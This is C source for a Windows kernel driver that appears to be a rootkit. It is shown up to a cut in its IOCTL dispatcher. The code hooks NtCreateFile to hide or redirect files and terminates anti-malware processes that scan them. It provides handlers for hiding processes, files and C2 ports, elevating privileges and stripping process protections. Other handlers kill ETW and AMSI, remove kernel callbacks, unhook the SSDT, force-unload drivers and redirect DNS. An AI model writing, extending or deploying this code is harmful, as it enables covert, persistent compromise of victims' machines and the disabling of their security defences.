#include "ZwSwapCert.h"
#include "header.h"
#include <intrin.h>
#include <fltKernel.h>
#include "Hooks.h"

#define POOL_TAG_PATCH 'hctP'

// Global tracking variables protected by standard architecture designs
// Note: If you spawn many processes at once, wrap these with a local KSPIN_LOCK
HANDLE g_TargetCreatingProcessId = NULL;
HANDLE g_SpoofedParentPid = NULL;

#pragma warning(disable:4201) // nameless struct/union
#pragma warning(disable:4211) // redefined extern to static
#pragma warning(disable:4206) // translation unit is empty
#pragma warning(disable:4267) // conversion from 'size_t' to 'ULONG' structural truncations
#pragma warning(disable:4210) // Nonstandard extension used: function given file scope
#pragma warning(disable:4002) // Clears out remaining formatting artifact loops

#define RELATIVE(x)      (-(x))
#define NANOSECONDS(nanos)   (((nanos) + 99) / 100)
#define MICROSECONDS(micros)  (((micros) * 10)
#define MILLISECONDS(milli)   (((milli) * 10000))
#define SECONDS(secs)         (((secs) * 10000000))


#ifdef DBG
// Debug build: map KdPrint directly to standard DbgPrint formatting
#define LogMessage(format, ...) DbgPrint("[.] " format, __VA_ARGS__)
#else
// Release build: evaluate to absolutely nothing (zero CPU overhead)
#define LogMessage(format, ...) ((void)0)
#endif


/*Hiding files..*/

#pragma pack(push, 1)
typedef struct _FileOperation {
    int Pid;
    wchar_t Filename[260];
} FileOperation;
#pragma pack(pop)

// --- System Process Enumeration Structures ---
typedef struct _SYSTEM_PROCESS_INFORMATION {
    ULONG NextEntryOffset;
    ULONG NumberOfThreads;
    LARGE_INTEGER WorkingSetPrivateSize;
    ULONG HardFaultCount;
    ULONG NumberOfThreadsHighWatermark;
    ULONGLONG CycleTime;
    LARGE_INTEGER CreateTime;
    LARGE_INTEGER UserTime;
    LARGE_INTEGER KernelTime;
    UNICODE_STRING ImageName;
    LONG BasePriority;
    HANDLE UniqueProcessId;
    HANDLE InheritedFromUniqueProcessId;
    ULONG HandleCount;
    ULONG SessionId;
    ULONG_PTR UniqueProcessKey;
    SIZE_T PeakVirtualSize;
    SIZE_T VirtualSize;
    ULONG PageFaultCount;
    SIZE_T PeakWorkingSetSize;
    SIZE_T WorkingSetSize;
    SIZE_T QuotaPeakPagedPoolUsage;
    SIZE_T QuotaPagedPoolUsage;
    SIZE_T QuotaPeakNonPagedPoolUsage;
    SIZE_T QuotaNonPagedPoolUsage;
    SIZE_T PagefileUsage;
    SIZE_T PeakPagefileUsage;
    SIZE_T PrivatePageCount;
    LARGE_INTEGER ReadOperationCount;
    LARGE_INTEGER WriteOperationCount;
    LARGE_INTEGER OtherOperationCount;
    LARGE_INTEGER ReadTransferCount;
    LARGE_INTEGER WriteTransferCount;
    LARGE_INTEGER OtherTransferCount;
} SYSTEM_PROCESS_INFORMATION, * PSYSTEM_PROCESS_INFORMATION;

// Define the System Information Class Enum
typedef enum _SYSTEM_INFORMATION_CLASS {
    SystemProcessInformation = 5
} SYSTEM_INFORMATION_CLASS;

// Function prototype for the native query API
NTSTATUS NTAPI ZwQuerySystemInformation(
    IN SYSTEM_INFORMATION_CLASS SystemInformationClass,
    OUT PVOID SystemInformation,
    IN ULONG SystemInformationLength,
    OUT PULONG ReturnLength OPTIONAL
);

// Define a clean structural format to pass back to user-mode
#pragma pack(push, 8)
typedef struct _VISIBLE_PROCESS_ENTRY {
    ULONG Pid;
    ULONG ParentPid;
    wchar_t ImageName[64];
} VISIBLE_PROCESS_ENTRY;

// Support returning up to 512 running visible processes
#define MAX_VISIBLE_PROCESSES 512
typedef struct _VISIBLE_PROCESS_DATA {
    ULONG Count;
    VISIBLE_PROCESS_ENTRY Processes[MAX_VISIBLE_PROCESSES];
} VISIBLE_PROCESS_DATA;
#pragma pack(pop)


#ifndef PROCESS_TERMINATE
#define PROCESS_TERMINATE (0x0001) // Native Win32 standard termination bitmask
#endif


// ============================================================================
// DOCUMENTED KERNEL CALLBACK ROUTINE
// ============================================================================
//  
void OnProcessCreateNotify(
    _In_ HANDLE ParentId,
    _In_ HANDLE ProcessId,
    _In_ BOOLEAN Create
) {
    // Keep . parameters safe from unreferenced warnings
    UNREFERENCED_PARAMETER(ParentId);
    UNREFERENCED_PARAMETER(ProcessId);

    // Legacy logic: 'Create' is TRUE if a process is spawning, FALSE if it is closing
    if (Create) {
        if (g_TargetCreatingProcessId != NULL && ParentId == g_TargetCreatingProcessId) {
            // . custom Parent PID spoof tracking assignments
            g_TargetCreatingProcessId = NULL;
            g_SpoofedParentPid = NULL;
        }
    }
}


NTSTATUS WINAPI FakeNtCreateFile2(PHANDLE FileHandle, ACCESS_MASK DesiredAccess,
    POBJECT_ATTRIBUTES ObjectAttributes,
    PIO_STATUS_BLOCK IoStatusBlock,
    PLARGE_INTEGER AllocationSize,
    ULONG FileAttributes, ULONG ShareAccess,
    ULONG CreateDisposition, ULONG CreateOptions,
    PVOID EaBuffer, ULONG EaLength) {
    NTSTATUS status = STATUS_UNSUCCESSFUL;

    if (!ObjectAttributes) { return STATUS_INVALID_PARAMETER; }

    __try {
        __try {
            if (ObjectAttributes && ObjectAttributes->ObjectName &&
                ObjectAttributes->ObjectName->Buffer) {

                // Check if the filename matches the hook list
                if (wcsstr(ObjectAttributes->ObjectName->Buffer, xHooklist.filename) &&
                    !wcsstr(ObjectAttributes->ObjectName->Buffer, L".lnk")) {

                    // FIX: Changed from PVOID to PEPROCESS to eliminate warning C4133
                    PEPROCESS process = NULL;

                    NTSTATUS ret = PsLookupProcessByProcessId(
                        (HANDLE)PsGetCurrentProcessId(), &process);

                    if (ret != STATUS_SUCCESS) {
                        if (ret == STATUS_INVALID_PARAMETER) {
                            LogMessage("the process ID was not found.\n");
                        }
                        if (ret == STATUS_INVALID_CID) {
                            LogMessage("the specified client ID is not valid.\n");
                        }
                        return STATUS_UNSUCCESSFUL;
                    }

                    RtlCopyUnicodeString(ObjectAttributes->ObjectName,
                        &xHooklist.decoyFile);

                    ObjectAttributes->ObjectName->Length = xHooklist.decoyFile.Length;
                    ObjectAttributes->ObjectName->MaximumLength =
                        xHooklist.decoyFile.MaximumLength;

                    // Safely perform pointer arithmetic on the process pointer
                    ULONG_PTR EProtectionLevel =
                        (ULONG_PTR)process + eoffsets.protection_offset;

                    // CRITICAL FIX: Read the protection level BEFORE dereferencing the process object
                    if (*(BYTE*)EProtectionLevel ==
                        global_protection_levels.PS_PROTECTED_ANTIMALWARE_LIGHT) {
                        LogMessage("anti-malware trying to scan it!!\n");

                        status = ZwTerminateProcess(ZwCurrentProcess(), STATUS_SUCCESS);
                        if (!NT_SUCCESS(status)) {
                            LogMessage("Failed to terminate the anti-malware: %08X\n", status);
                        }
                        else {
                            LogMessage("anti-malware terminated successfully.\n");
                        }
                    }

                    // Safe to dereference now that we are done accessing its fields
                    if (process) {
                        ObDereferenceObject(process);
                    }

                    return (IoCreateFile(FileHandle, DesiredAccess, ObjectAttributes,
                        IoStatusBlock, AllocationSize, FileAttributes,
                        ShareAccess, CreateDisposition, CreateOptions,
                        EaBuffer, EaLength, CreateFileTypeNone,
                        (PVOID)NULL, 0));
                }
            }

            return (IoCreateFile(FileHandle, DesiredAccess, ObjectAttributes,
                IoStatusBlock, AllocationSize, FileAttributes,
                ShareAccess, CreateDisposition, CreateOptions,
                EaBuffer, EaLength, CreateFileTypeNone, NULL, 0));

        }
        __except (GetExceptionCode() == STATUS_ACCESS_VIOLATION
            ? EXCEPTION_EXECUTE_HANDLER
            : EXCEPTION_CONTINUE_SEARCH) {
            LogMessage("An issue occurred while hooking NtCreateFile (Hook Removed) "
                "(%08X) \n",
                GetExceptionCode());

            write_to_read_only_memory(xHooklist.NtCreateFileAddress,
                &xHooklist.NtCreateFileOrigin,
                sizeof(xHooklist.NtCreateFileOrigin));
        }
    }
    __finally {
        // KeReleaseMutex(&Mutex, 0);
    }

    return (status);
}


NTSTATUS WINAPI FakeNtCreateFile3(PHANDLE FileHandle, ACCESS_MASK DesiredAccess,
    POBJECT_ATTRIBUTES ObjectAttributes,
    PIO_STATUS_BLOCK IoStatusBlock,
    PLARGE_INTEGER AllocationSize,
    ULONG FileAttributes, ULONG ShareAccess,
    ULONG CreateDisposition, ULONG CreateOptions,
    PVOID EaBuffer, ULONG EaLength) {
    NTSTATUS status = STATUS_UNSUCCESSFUL;
    if (!ObjectAttributes) {
        return STATUS_INVALID_PARAMETER;
    }

    __try {
        __try {
            if (ObjectAttributes && ObjectAttributes->ObjectName &&
                ObjectAttributes->ObjectName->Buffer) {

                // Check if the filename matches the hook list
                if (wcsstr(ObjectAttributes->ObjectName->Buffer, xHooklist.filename)) {

                    // FIX: Changed from PVOID to PEPROCESS to eliminate warning C4133
                    PEPROCESS process = NULL;

                    NTSTATUS ret = PsLookupProcessByProcessId(
                        (HANDLE)PsGetCurrentProcessId(), &process);

                    if (ret != STATUS_SUCCESS) {
                        if (ret == STATUS_INVALID_PARAMETER) {
                            LogMessage("the process ID was not found.\n");
                        }

                        if (ret == STATUS_INVALID_CID) {
                            LogMessage("the specified client ID is not valid.\n");
                        }

                        return STATUS_UNSUCCESSFUL;
                    }

                    // Calculate protection offset
                    ULONG_PTR EProtectionLevel =
                        (ULONG_PTR)process + eoffsets.protection_offset;

                    // CRITICAL FIX: Evaluate protection level before dereferencing the object
                    if (*(BYTE*)EProtectionLevel ==
                        global_protection_levels.PS_PROTECTED_ANTIMALWARE_LIGHT) {
                        LogMessage("anti-malware trying to scan it!!\n");

                        status = ZwTerminateProcess(ZwCurrentProcess(), STATUS_SUCCESS);
                        if (!NT_SUCCESS(status)) {
                            LogMessage("Failed to terminate the anti-malware: %08X\n", status);
                        }
                        else {
                            LogMessage("anti-malware terminated successfully.\n");
                        }
                    }

                    // Safe to dereference now
                    if (process) {
                        ObDereferenceObject(process);
                    }

                    return (IoCreateFile(FileHandle, DesiredAccess, ObjectAttributes,
                        IoStatusBlock, AllocationSize, FileAttributes,
                        ShareAccess, CreateDisposition, CreateOptions,
                        EaBuffer, EaLength, CreateFileTypeNone,
                        (PVOID)NULL, 0));
                }
            }

            return (IoCreateFile(FileHandle, DesiredAccess, ObjectAttributes,
                IoStatusBlock, AllocationSize, FileAttributes,
                ShareAccess, CreateDisposition, CreateOptions,
                EaBuffer, EaLength, CreateFileTypeNone, (PVOID)NULL,
                0));
        }
        __except (GetExceptionCode() == STATUS_ACCESS_VIOLATION
            ? EXCEPTION_EXECUTE_HANDLER
            : EXCEPTION_CONTINUE_SEARCH) {
            LogMessage("An issue occurred while hooking NtCreateFile (Hook Removed) "
                "(%08X) \n",
                GetExceptionCode());

            write_to_read_only_memory(xHooklist.NtCreateFileAddress,
                &xHooklist.NtCreateFileOrigin,
                sizeof(xHooklist.NtCreateFileOrigin));
        }
    }
    __finally {
        // KeReleaseMutex(&Mutex, 0);
    }

    return (status);
}

NTSTATUS WINAPI FakeNtCreateFile(PHANDLE FileHandle, ACCESS_MASK DesiredAccess,
    POBJECT_ATTRIBUTES ObjectAttributes,
    PIO_STATUS_BLOCK IoStatusBlock,
    PLARGE_INTEGER AllocationSize,
    ULONG FileAttributes, ULONG ShareAccess,
    ULONG CreateDisposition, ULONG CreateOptions,
    PVOID EaBuffer, ULONG EaLength) {

    int requestorPid = 0x0;

    if (!ObjectAttributes) {
        return STATUS_INVALID_PARAMETER;
    }

    __try {

        if (ObjectAttributes && ObjectAttributes->ObjectName &&
            ObjectAttributes->ObjectName->Buffer) {

            if (wcsstr(ObjectAttributes->ObjectName->Buffer, xHooklist.filename)) {

                LogMessage("Blocked : %wZ.\n", ObjectAttributes->ObjectName);

                //FLT_CALLBACK_DATA flt;

                //LogMessage("requestor pid %d\n",
                //    requestorPid = FltGetRequestorProcessId(&flt));
                                // Query current executing process ID directly without using uninitialized stack memory structures

                requestorPid = (int)(ULONG_PTR)PsGetCurrentProcessId();
                LogMessage("requestor pid %d\n", requestorPid);


                if ((ULONG)requestorPid == (ULONG)xHooklist.pID ||
                    !requestorPid) // more testing need to be done at this part ,used 0
                    // to avoid restricting the same process ...
                {

                    LogMessage("process allowed\n");

                    return (IoCreateFile(FileHandle, DesiredAccess, ObjectAttributes,
                        IoStatusBlock, AllocationSize, FileAttributes,
                        ShareAccess, CreateDisposition, CreateOptions,
                        EaBuffer, EaLength, CreateFileTypeNone,
                        (PVOID)NULL, 0));
                }

                return (STATUS_ACCESS_DENIED);
            }
        }

        return (IoCreateFile(
            FileHandle, DesiredAccess, ObjectAttributes, IoStatusBlock,
            AllocationSize, FileAttributes, ShareAccess, CreateDisposition,
            CreateOptions, EaBuffer, EaLength, CreateFileTypeNone, (PVOID)NULL, 0));
    }
    __except (GetExceptionCode() == STATUS_ACCESS_VIOLATION
        ? EXCEPTION_EXECUTE_HANDLER
        : EXCEPTION_CONTINUE_SEARCH) {
        LogMessage(
            "an issue occured while hooking NtCreateFile (Hook Removed ) (0x%08X) \n",
            GetExceptionCode());

        write_to_read_only_memory(xHooklist.NtCreateFileAddress,
            &xHooklist.NtCreateFileOrigin,
            sizeof(xHooklist.NtCreateFileOrigin));
    }
    // Note: __finally removed - cannot combine __except and __finally in same
    // __try block KeReleaseMutex(&Mutex, FALSE);
    return (STATUS_SUCCESS);
}

DWORD initializehooklist(Phooklist hooklist_s, fopera rfileinfo, int Option) {
    if (!hooklist_s || !rfileinfo.filename || (!rfileinfo.rpid && Option == 1)) {
        LogMessage("invalid structure provided \n");
		//ERROR_INVALID_PARAMETER is not defined in this context, so returning a generic error code
        return 0x57; // Fix: Use a defined error code
    }

    if ((uintptr_t)hooklist_s->NtCreateFileHookAddress ==
        (uintptr_t)&FakeNtCreateFile &&
        Option == 1 && hooklist_s->pID == rfileinfo.rpid) {
        LogMessage("Hook already active for function 1\n");
        return (STATUS_ALREADY_EXISTS);
    }

    else if ((uintptr_t)hooklist_s->NtCreateFileHookAddress ==
        (uintptr_t)&FakeNtCreateFile2 &&
        Option == 2) {
        LogMessage("Hook already active for function 2\n");
        return (STATUS_ALREADY_EXISTS);
    }

    else if ((uintptr_t)hooklist_s->NtCreateFileHookAddress ==
        (uintptr_t)&FakeNtCreateFile3 &&
        Option == 3) {
        LogMessage("Hook already active for function 3\n");
        return (STATUS_ALREADY_EXISTS);
    }

    if (Option == 1) {
        LogMessage("allowing PID %d\n", rfileinfo.rpid);

        hooklist_s->pID = rfileinfo.rpid;

        hooklist_s->NtCreateFileHookAddress = (uintptr_t*)&FakeNtCreateFile;
    }

    else if (Option == 2)
        hooklist_s->NtCreateFileHookAddress = (uintptr_t*)&FakeNtCreateFile2;
    else if (Option == 3)
        hooklist_s->NtCreateFileHookAddress = (uintptr_t*)&FakeNtCreateFile3;

    memcpy(hooklist_s->NtCreateFilePatch + 2,
        hooklist_s->NtCreateFileHookAddress, sizeof(void*));

    RtlCopyMemory(hooklist_s->filename, rfileinfo.filename,
        sizeof(rfileinfo.filename));

    write_to_read_only_memory(hooklist_s->NtCreateFileAddress,
        &hooklist_s->NtCreateFilePatch,
        sizeof(hooklist_s->NtCreateFilePatch));

    LogMessage("Hooks installed \n");

    return (0);
}

void unloadv(PDRIVER_OBJECT driverObject) {
    // CRITICAL FIX: Strip BOTH notify routines immediately on unload to prevent 0xCE BSODs
    PsSetCreateProcessNotifyRoutine(OnProcessCreateNotify, TRUE);
    PsRemoveLoadImageNotifyRoutine(AmsiImageLoadCallback);

    //__try {
    //    DeinitializeHooks();
    //    FreeArray(&hidePathsArr);
    //}
    //__except (EXCEPTION_EXECUTE_HANDLER) {
    //    LogMessage("[!] Exception caught during mid-stage driver unhooking.\n");
    //}
    __try {
        __try {
            // Restore file system hooks safely if mapped
            if (xHooklist.NtCreateFileAddress) {
                write_to_read_only_memory(xHooklist.NtCreateFileAddress,
                    xHooklist.NtCreateFileOrigin,
                    sizeof(xHooklist.NtCreateFileOrigin));
            }

            PrepareDriverForUnload();
        }
        __except (EXCEPTION_EXECUTE_HANDLER) {
            LogMessage("[!] Exception caught during mid-stage driver unhooking.\n");
        }
    }
    __finally {
        IoDeleteSymbolicLink(&SymbName);
        IoDeleteDevice(driverObject->DeviceObject);

        LogMessage("[+] Driver completely and safely unloaded from kernel space.\n");
    }
}
NTSTATUS processIoctlRequest(PDEVICE_OBJECT DeviceObject, PIRP Irp) {

    PIO_STACK_LOCATION pstack = IoGetCurrentIrpStackLocation(Irp);
    KPROCESSOR_MODE prevMode = ExGetPreviousMode();
    UNREFERENCED_PARAMETER(prevMode);

    int pstatus = 0;
    int inputInt = 0;
    BOOLEAN isIrpCompleted = FALSE;

    __try {
        // if system offsets not supported / disable features
        // that require the use of offsets to avoid crash
        if (pstack->Parameters.DeviceIoControl.IoControlCode >= HIDE_PROC &&
            pstack->Parameters.DeviceIoControl.IoControlCode <=
            UNPROTECT_ALL_PROCESSES &&
            xHooklist.check_off) {
            pstatus = ERROR_UNSUPPORTED_OFFSET;
            __leave;
        }

        /*
        if (prevMode == UserMode && Irp->AssociatedIrp.SystemBuffer) {
          __try {
            ProbeForRead(Irp->AssociatedIrp.SystemBuffer,
                         pstack->Parameters.DeviceIoControl.InputBufferLength, 1);
          } __except (EXCEPTION_EXECUTE_HANDLER) {
            pstatus = GetExceptionCode();
            LogMessage("ProbeForRead failed :((((((  : 0x%08X\n", pstatus);
            __leave;
          }
        }
        */

        switch (pstack->Parameters.DeviceIoControl.IoControlCode) {
        case HIDE_PROC: {
            if (pstack->Parameters.DeviceIoControl.InputBufferLength < sizeof(int)) {
                pstatus = STATUS_BUFFER_TOO_SMALL;
                break;
            }
            RtlCopyMemory(&inputInt, Irp->AssociatedIrp.SystemBuffer,
                sizeof(inputInt));

            pstatus = HideProcess(inputInt);

            //LogMessage("Received input value: %d\n", inputInt);
            break;
        }
        case LIST_HIDDEN_FILES_CTL: {
            ULONG bytesWritten = 0;
            pstatus = ListHiddenFiles(
                Irp->AssociatedIrp.SystemBuffer,
                pstack->Parameters.DeviceIoControl.OutputBufferLength,
                &bytesWritten
            );

            Irp->IoStatus.Status = pstatus;
            Irp->IoStatus.Information = bytesWritten;

            IoCompleteRequest(Irp, IO_NO_INCREMENT);
            isIrpCompleted = TRUE;
            break;
        }
        case IOCTL_ADD_HIDDEN_PATH: {
            ULONG inputLength = pstack->Parameters.DeviceIoControl.InputBufferLength;
            PWCHAR pInBuffer = (PWCHAR)Irp->AssociatedIrp.SystemBuffer;

            // Validation: Ensure the string fits within standard MAX_PATH boundaries
            if (pInBuffer == NULL || inputLength == 0 || inputLength > (MAX_PATH * sizeof(WCHAR))) {
                pstatus = STATUS_INVALID_BUFFER_SIZE;
                break;
            }

            ULONG charCount = inputLength / sizeof(WCHAR);

            // Populate . structure
            path_t path = { 0 };
            path.length = charCount;

            // Secure copy string bytes directly without offset slicing modifications
            RtlCopyMemory(path.path, pInBuffer, inputLength);
            ForceNullTerminationWide(path.path, path.length);

            // Insert into the array tracking slots
            if (InsertToArray(&hidePathsArr, path)) {
                DbgPrintEx(0, 0, "[ControlCenter] Added path to hide list: SZ:%u, STR:%S\n", path.length, path.path);
                pstatus = STATUS_SUCCESS;
            }
            else {
                DbgPrintEx(0, 0, "[-] [ControlCenter] Failed to add path to hide list\n");
                pstatus = STATUS_INSUFFICIENT_RESOURCES;
            }
            break;
        }

                                  // ====================================================================
                                  // CASE 2: REMOVE PATH FROM THE TABLE
                                  // ====================================================================
        case IOCTL_REMOVE_HIDDEN_PATH: {
            ULONG inputLength = pstack->Parameters.DeviceIoControl.InputBufferLength;
            PWCHAR pInBuffer = (PWCHAR)Irp->AssociatedIrp.SystemBuffer;

            if (pInBuffer == NULL || inputLength == 0 || inputLength > (MAX_PATH * sizeof(WCHAR))) {
                pstatus = STATUS_INVALID_BUFFER_SIZE;
                break;
            }

            ULONG charCount = inputLength / sizeof(WCHAR);

            path_t path = { 0 };
            path.length = charCount;
            RtlCopyMemory(path.path, pInBuffer, inputLength);
            ForceNullTerminationWide(path.path, path.length);

            if (RemoveFromArray(&hidePathsArr, path)) {
                DbgPrintEx(0, 0, "[ControlCenter] Removed path from hide list: SZ:%u, STR:%S\n", path.length, path.path);
                pstatus = STATUS_SUCCESS;
            }
            else {
                DbgPrintEx(0, 0, "[-] [ControlCenter] Failed to remove path from hide list\n");
                pstatus = STATUS_NOT_FOUND;
            }
            break;
        }

                                     // ====================================================================
                                     // CASE 3: TOGGLE FILTER STATE ACTIVATION (ON)
                                     // ====================================================================
        case IOCTL_ENABLE_PATH_FILTER: {
            enableHidePrefix = TRUE;
            DbgPrintEx(0, 0, "[ControlCenter] Path filter mechanism successfully enabled\n");
            pstatus = STATUS_SUCCESS;
            break;
        }

                                     // ====================================================================
                                     // CASE 4: TOGGLE FILTER STATE ACTIVATION (OFF)
                                     // ====================================================================
        case IOCTL_DISABLE_PATH_FILTER: {
            enableHidePrefix = FALSE;
            DbgPrintEx(0, 0, "[ControlCenter] Path filter mechanism successfully disabled\n");
            pstatus = STATUS_SUCCESS;
            break;
        }
        case UNHIDE_PROC_CTL: {
			LogMessage("[Chaos] UNHIDE_PROC_CTL query snapshot requested\n");
            if (pstack->Parameters.DeviceIoControl.InputBufferLength < sizeof(int)) {
                pstatus = STATUS_BUFFER_TOO_SMALL;
                break;
            }
            RtlCopyMemory(&inputInt, Irp->AssociatedIrp.SystemBuffer, sizeof(inputInt));

            pstatus = UnhideProcess(inputInt);
            break;
        }
        case PRIVILEGE_ELEVATION: {
            if (pstack->Parameters.DeviceIoControl.InputBufferLength < sizeof(int)) {
                pstatus = STATUS_BUFFER_TOO_SMALL;
                break;
            }

            RtlCopyMemory(&inputInt, Irp->AssociatedIrp.SystemBuffer,
                sizeof(inputInt));

            pstatus = PrivilegeElevationForProcess(inputInt);

            //LogMessage("Received input value: %d\n", inputInt);

            break;
        }
        case LIST_ALL_SYSTEM_PROCESSES_CTL: {
            LogMessage("[Chaos] LIST_ALL_SYSTEM_PROCESSES_CTL query snapshot requested\n");

            ULONG bytesWritten = 0;
            pstatus = EnumerateAllSystemProcesses(
                Irp->AssociatedIrp.SystemBuffer,
                pstack->Parameters.DeviceIoControl.OutputBufferLength,
                &bytesWritten
            );

            Irp->IoStatus.Status = pstatus;
            Irp->IoStatus.Information = bytesWritten;

            IoCompleteRequest(Irp, IO_NO_INCREMENT);
            isIrpCompleted = TRUE;
            break;
        }

        case CR_SET_PROTECTION_LEVEL_CTL: {
            if (pstack->Parameters.DeviceIoControl.InputBufferLength <
                sizeof(CR_SET_PROTECTION_LEVEL)) {
                pstatus = STATUS_BUFFER_TOO_SMALL;
                break;
            }

            PCR_SET_PROTECTION_LEVEL Args = Irp->AssociatedIrp.SystemBuffer;

            pstatus = ChangeProtectionLevel(Args);

            break;
        }

        case RESTRICT_ACCESS_TO_FILE_CTL: {
            if (pstack->Parameters.DeviceIoControl.InputBufferLength <
                sizeof(fopera)) {
                pstatus = STATUS_BUFFER_TOO_SMALL;
                break;
            }
            fopera rfileinfo = { 0 };
            RtlCopyMemory(&rfileinfo, Irp->AssociatedIrp.SystemBuffer,
                sizeof(rfileinfo));

            pstatus = initializehooklist(&xHooklist, rfileinfo, 1);
            //LogMessage("File access restricted ");
            break;
        }

        case PROTECT_FILE_AGAINST_ANTI_MALWARE_CTL: {
            if (pstack->Parameters.DeviceIoControl.InputBufferLength <
                sizeof(fopera)) {
                pstatus = STATUS_BUFFER_TOO_SMALL;
                break;
            }
            fopera rfileinfo = { 0 };
            RtlCopyMemory(&rfileinfo, Irp->AssociatedIrp.SystemBuffer,
                sizeof(rfileinfo));

            pstatus = initializehooklist(&xHooklist, rfileinfo, 3);
            //LogMessage(" file protected against anti-malware processes ");
            break;
        }

        case BYPASS_INTEGRITY_FILE_CTL: //
        {
            if (pstack->Parameters.DeviceIoControl.InputBufferLength <
                sizeof(fopera)) {
                pstatus = STATUS_BUFFER_TOO_SMALL;
                break;
            }
            fopera rfileinfo = { 0 };
            RtlCopyMemory(&rfileinfo, Irp->AssociatedIrp.SystemBuffer,
                sizeof(rfileinfo));
            pstatus = initializehooklist(&xHooklist, rfileinfo, 2);

            //LogMessage("bypass integrity check ");
            break;
        }

        case UNPROTECT_ALL_PROCESSES: {
            pstatus = UnprotectAllProcesses();

            //LogMessage("all Processes Protection has been removed");
            break;
        }

        case ZWSWAPCERT_CTL: {
            if (NT_SUCCESS(pstatus = ScDriverEntry(DeviceObject->DriverObject,
                registryPathCopy))) {
                LogMessage("{ZwSwapCert} Driver swapped in memory and on disk.\n");

            }
            else {
                LogMessage("{ZwSwapCert} Failed to swap driver \n");
            }
            break;
        }

                           // ================================================================
                           // AV/EDR BYPASS IOCTLs
                           // ================================================================

        case KILL_ETW_CTL: {
            LogMessage("[Chaos] KILL_ETW_CTL received\n");
            pstatus = KillEtw();
            break;
        }

        case KILL_AMSI_CTL: {
            LogMessage("[Chaos] KILL_AMSI_CTL received\n");
            HANDLE targetPid = NULL;
            if (pstack->Parameters.DeviceIoControl.InputBufferLength >=
                sizeof(HANDLE)) {
                RtlCopyMemory(&targetPid, Irp->AssociatedIrp.SystemBuffer,
                    sizeof(HANDLE));
            }
            pstatus = KillAmsi(targetPid);
            break;
        }

        case KILL_PROCESS_CALLBACKS_CTL: {
            LogMessage("[Chaos] KILL_PROCESS_CALLBACKS_CTL received\n");
            pstatus = KillProcessCallbacks();
            break;
        }

        case KILL_THREAD_CALLBACKS_CTL: {
            LogMessage("[Chaos] KILL_THREAD_CALLBACKS_CTL received\n");
            pstatus = KillThreadCallbacks();
            break;
        }

        case KILL_IMAGE_CALLBACKS_CTL: {
            LogMessage("[Chaos] KILL_IMAGE_CALLBACKS_CTL received\n");
            pstatus = KillImageCallbacks();
            break;
        }

        case KILL_REGISTRY_CALLBACKS_CTL: {
            LogMessage("[Chaos] KILL_REGISTRY_CALLBACKS_CTL received\n");
            pstatus = KillRegistryCallbacks();
            break;
        }

        case KILL_ALL_CALLBACKS_CTL: {
            LogMessage("[Chaos] KILL_ALL_CALLBACKS_CTL received\n");
            pstatus = KillAllCallbacks();
            break;
        }

        case FORCE_UNLOAD_DRIVER_CTL: {
            //LogMessage("[Chaos] FORCE_UNLOAD_DRIVER_CTL received\n");
            if (pstack->Parameters.DeviceIoControl.InputBufferLength <
                sizeof(DRIVER_UNLOAD_REQUEST)) {
                pstatus = STATUS_BUFFER_TOO_SMALL;
                break;
            }
            PDRIVER_UNLOAD_REQUEST req =
                (PDRIVER_UNLOAD_REQUEST)Irp->AssociatedIrp.SystemBuffer;
            UNICODE_STRING driverName;
            RtlInitUnicodeString(&driverName, req->DriverName);
            pstatus = ForceUnloadDriver(&driverName);
            break;
        }

        case UNHOOK_SSDT_CTL: {
            LogMessage("[Chaos] UNHOOK_SSDT_CTL received\n");
            pstatus = UnhookSsdt();
            break;
        }

        case LIST_SSDT_HOOKS_CTL: {
            LogMessage("[Chaos] LIST_SSDT_HOOKS_CTL received\n");
            ULONG bytesWritten = 0;
            pstatus = ListSsdtHooks(
                Irp->AssociatedIrp.SystemBuffer,
                pstack->Parameters.DeviceIoControl.OutputBufferLength, &bytesWritten);
            Irp->IoStatus.Information = bytesWritten;
            break;
        }

                                // ================================================================
                                // NETWORKING IOCTLs
                                // ================================================================

        case HIDE_PORT_CTL: {
            LogMessage("[Chaos] HIDE_PORT_CTL received\n");
            if (pstack->Parameters.DeviceIoControl.InputBufferLength <
                sizeof(PORT_REQUEST)) {
                pstatus = STATUS_BUFFER_TOO_SMALL;
                break;
            }
            PPORT_REQUEST req = (PPORT_REQUEST)Irp->AssociatedIrp.SystemBuffer;
            pstatus = HidePort(req->Port, req->IsTcp);
            break;
        }

        case UNHIDE_PORT_CTL: {
            LogMessage("[Chaos] UNHIDE_PORT_CTL received\n");
            if (pstack->Parameters.DeviceIoControl.InputBufferLength <
                sizeof(PORT_REQUEST)) {
                pstatus = STATUS_BUFFER_TOO_SMALL;
                break;
            }
            PPORT_REQUEST req = (PPORT_REQUEST)Irp->AssociatedIrp.SystemBuffer;
            pstatus = UnhidePort(req->Port, req->IsTcp);
            break;
        }

        case HIDE_ALL_C2_CTL: {
            LogMessage("[Chaos] HIDE_ALL_C2_CTL received\n");
            pstatus = HideAllC2Ports();
            break;
        }

        case ADD_DNS_RULE_CTL: {
            LogMessage("[Chaos] ADD_DNS_RULE_CTL received\n");
            if (pstack->Parameters.DeviceIoControl.InputBufferLength <
                sizeof(DNS_REQUEST)) {
                pstatus = STATUS_BUFFER_TOO_SMALL;
                break;
            }
            PDNS_REQUEST req = (PDNS_REQUEST)Irp->AssociatedIrp.SystemBuffer;
            pstatus = AddDnsRule(req->Domain, req->RedirectIp);
            break;
        }

        case REMOVE_DNS_RULE_CTL: {
            LogMessage("[Chaos] REMOVE_DNS_RULE_CTL received\n");
            if (pstack->Parameters.DeviceIoControl.InputBufferLength <
                sizeof(DNS_REQUEST)) {
                pstatus = STATUS_BUFFER_TOO_SMALL;
                break;
            }
            PDNS_REQUEST req = (PDNS_REQUEST)Irp->AssociatedIrp.SystemBuffer;
            pstatus = RemoveDnsRule(req->Domain);
            break;
        }

        case LIST_DNS_RULES_CTL: {
            LogMessage("[Chaos] LIST_DNS_RULES_CTL received\n");
            ULONG bytesWritten = 0;
            pstatus = ListDnsRules(
                Irp->AssociatedIrp.SystemBuffer,
                pstack->Parameters.DeviceIoControl.OutputBufferLength, &bytesWritten);
            Irp->IoStatus.Information = bytesWritten;
            break;
        }

        case BLOCK_IP_CTL: {
            LogMessage("[Chaos] BLOCK_IP_CTL received\n");
            if (pstack->Parameters.DeviceIoControl.InputBufferLength <
                sizeof(IP_REQUEST)) {
                pstatus = STATUS_BUFFER_TOO_SMALL;
                break;
            }
            PIP_REQUEST req = (PIP_REQUEST)Irp->AssociatedIrp.SystemBuffer;
            pstatus = BlockIp(DeviceObject, req->Ip, req->Port);
            break;
        }

        case UNBLOCK_IP_CTL: {
